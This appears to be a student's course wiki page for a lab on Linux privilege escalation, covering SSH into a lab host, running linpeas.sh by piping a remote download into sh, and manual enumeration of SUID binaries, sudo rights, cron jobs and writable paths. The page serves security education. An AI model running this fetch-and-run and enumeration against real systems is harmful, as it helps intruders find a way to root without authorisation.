## [Main Doc](https://github.com/sophialevasseur/SEC-335/wiki/Week-7-%E2%80%90-Linux-Privilege-Escalation)

# Connect and Confirm
<img width="859" height="210" alt="image" src="https://github.com/user-attachments/assets/3ad5969b-2676-46ca-8087-0f8bc261084d" />

***

* Execute the following commands:
``` 
`ssh -p 10001 bthomas@192.168.3.205`
`id; sudo -l`
```

<img width="1050" height="188" alt="image" src="https://github.com/user-attachments/assets/46bc0087-f19e-4486-9693-023478e662fe" />

***

# Automated Discovery: linpeas.sh
*The standard tool to run first is linpeas.sh, from the PEASS-ng project. It is a shell script that checks hundreds of common misconfigurations and prints what it finds, colour-coded by how likely each finding is to lead to root.

<img width="852" height="174" alt="image" src="https://github.com/user-attachments/assets/ce0f8d48-b29b-4c43-b8b3-6ebeefd4142c" />

***

* Run the following from the victim's shell:
```
curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

<img width="851" height="632" alt="image" src="https://github.com/user-attachments/assets/1cc9d447-24f8-4917-810f-5229f4b67f80" />

***

| linpeas section | Lab vector it reveals | 
| -- | -- |
| SUID binaries | V7 (/opt/lab/bin/python3 stands out from stock /usr/bin/*) |
| sudo (sudo -l output) | V2 (NOPASSWD: /usr/bin/find /opt/lab/tools/*) |
| Cron jobs & writable cron files | V1, V3, V4 (/etc/cron.d/lab-*, world-writable scripts, the missing agent binary) |
| Writable PATH dirs / PATH abuse | V5 (/etc/profile.d/lab-path.sh → /opt/lab/bin) |
| World-writable directories | V1, V4, V5, V6 (/opt/lab/bin 0777; V6's /etc/update-motd.d 777) |
| Credentials in files | (covered by general hunt; grep -r password /opt /var/www habit) |


# Manual Enumeration (the habit to teach)
* Automated tools point; you confirm by hand. Run these as bthomas. Every flag is explained below the block - an unexplained flag is an unlearned flag.

<img width="846" height="195" alt="image" src="https://github.com/user-attachments/assets/6fd758d8-3890-420e-bd40-41a52b772a32" />

***

```
id; sudo -l                                    # who am I, what can I run as root?
find / -perm -4000 -type f 2>/dev/null          # SUID binaries          → V7
ls -la /etc/cron.d/ /etc/crontab                # root-scheduled jobs    → V1, V3, V4
grep -R "" /etc/cron.d/ 2>/dev/null             # which scripts root runs
find /opt /usr/local /etc -writable -type d 2>/dev/null   # writable dirs → V1, V4, V5, V6
find /opt /etc -writable -type f 2>/dev/null    # writable root-owned files → V3
cat /etc/profile.d/*.sh                         # PATH manipulation      → V5
```

| Commands | Output |
| - | - |
| `id; sudo -l` | - |
| `find / -perm -4000 -type f 2>/dev/null` | - |
| `ls -la /etc/cron.d/ /etc/crontab` | - |
| `grep -R "" /etc/cron.d/ 2>/dev/null` | - |
| `find /opt /usr/local /etc -writable -type d` 2>/dev/null` |
| `find /opt /etc -writable -type f 2>/dev/null` | - |
| `cat /etc/profile.d/*.sh` | - |











